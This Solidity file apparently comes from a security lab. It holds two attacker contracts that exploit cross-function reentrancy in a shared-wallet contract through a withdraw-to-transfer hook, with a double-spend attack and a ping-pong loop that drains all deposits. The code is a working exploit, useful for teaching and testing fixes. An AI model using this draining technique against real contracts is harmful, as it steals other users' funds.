// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

/// @notice Interface shared by SharedWallet and SharedWalletFixed, so the same
///         attacker runs unchanged against the vulnerable and the fixed contract.
interface ISharedWallet {
    function deposit() external payable;
    function withdraw() external;
    function transfer(address to, uint256 amount) external;
    function balances(address user) external view returns (uint256);
}

/// @title Accomplice
/// @author Hilmi Ouelhazi (EtherShield, pair 1)
/// @notice Second attacker-controlled account. In the ping-pong attack its own
///         withdraw() hook moves the stale credit back to the main attacker, so the
///         two accounts bounce one balance between them and drain the wallet.
/// @dev Lab use on a local network (Remix VM) only.
contract Accomplice {
    ISharedWallet public immutable wallet;
    address public immutable attacker;
    uint256 public stake;
    bool public bounce;

    constructor(address wallet_) {
        wallet = ISharedWallet(wallet_);
        attacker = msg.sender;
    }

    function configure(uint256 stake_, bool bounce_) external {
        require(msg.sender == attacker, "not attacker");
        stake = stake_;
        bounce = bounce_;
    }

    /// @notice Withdraw the credit currently parked on this account.
    function cashOut() external {
        require(msg.sender == attacker, "not attacker");
        wallet.withdraw();
    }

    function sweep() external {
        require(msg.sender == attacker, "not attacker");
        (bool ok, ) = payable(attacker).call{value: address(this).balance}("");
        require(ok, "sweep failed");
    }

    /// @dev When the wallet pays us, bounce the stale credit back to the attacker.
    receive() external payable {
        if (bounce && msg.sender == address(wallet)) {
            wallet.transfer(attacker, stake);
        }
    }
}

/// @title SharedWalletAttacker
/// @author Hilmi Ouelhazi (EtherShield, pair 1)
/// @notice Proves cross-function reentrancy in SharedWallet. The withdraw() hook
///         re-enters a DIFFERENT function, transfer(), so a guard on withdraw()
///         alone would not stop it. Two attacks:
///         1. attackDoubleSpend() - one stake deposited, two taken out.
///         2. attackDrain()       - attacker and accomplice bounce one balance
///                                  between them, draining every honest deposit.
/// @dev Lab use on a local network (Remix VM) only.
contract SharedWalletAttacker {
    ISharedWallet public immutable wallet;
    Accomplice public immutable accomplice;
    address public immutable owner;

    uint256 public stake;
    bool private hooked; // true while receive() should re-enter transfer()

    constructor(address wallet_) {
        wallet = ISharedWallet(wallet_);
        owner = msg.sender;
        accomplice = new Accomplice(wallet_);
    }

    /// @notice Attack 1: single cross-function re-entry, double spend.
    function attackDoubleSpend() external payable {
        require(msg.sender == owner, "not owner");
        stake = msg.value;
        wallet.deposit{value: msg.value}();

        hooked = true;
        wallet.withdraw();     // receive() moves our stale credit to the accomplice
        hooked = false;

        accomplice.cashOut();  // accomplice withdraws that credit as real ETH
        accomplice.sweep();
    }

    /// @notice Attack 2: ping-pong drain until the wallet cannot pay a full stake.
    function attackDrain() external payable {
        require(msg.sender == owner, "not owner");
        stake = msg.value;
        accomplice.configure(msg.value, true);
        wallet.deposit{value: msg.value}();

        // Round 1 parks the credit on the accomplice via the withdraw->transfer hook.
        hooked = true;
        wallet.withdraw();
        hooked = false;

        // Each cashOut pays the accomplice a stake and bounces the credit back to us;
        // each of our withdraws pays us a stake and bounces it back. The single credit
        // never dies, so every honest deposit leaves the wallet.
        while (address(wallet).balance >= stake) {
            accomplice.cashOut();               // pays accomplice, credit -> attacker
            if (address(wallet).balance < stake) break;
            hooked = true;
            wallet.withdraw();                  // pays attacker, credit -> accomplice
            hooked = false;
        }

        accomplice.sweep();
    }

    /// @dev withdraw() sends ETH here before clearing our balance; we re-enter
    ///      transfer() while balances[this] still reads `stake`.
    receive() external payable {
        if (msg.sender == address(wallet) && hooked) {
            wallet.transfer(address(accomplice), stake);
        }
    }

    function collect() external {
        require(msg.sender == owner, "not owner");
        (bool ok, ) = payable(owner).call{value: address(this).balance}("");
        require(ok, "collect failed");
    }
}
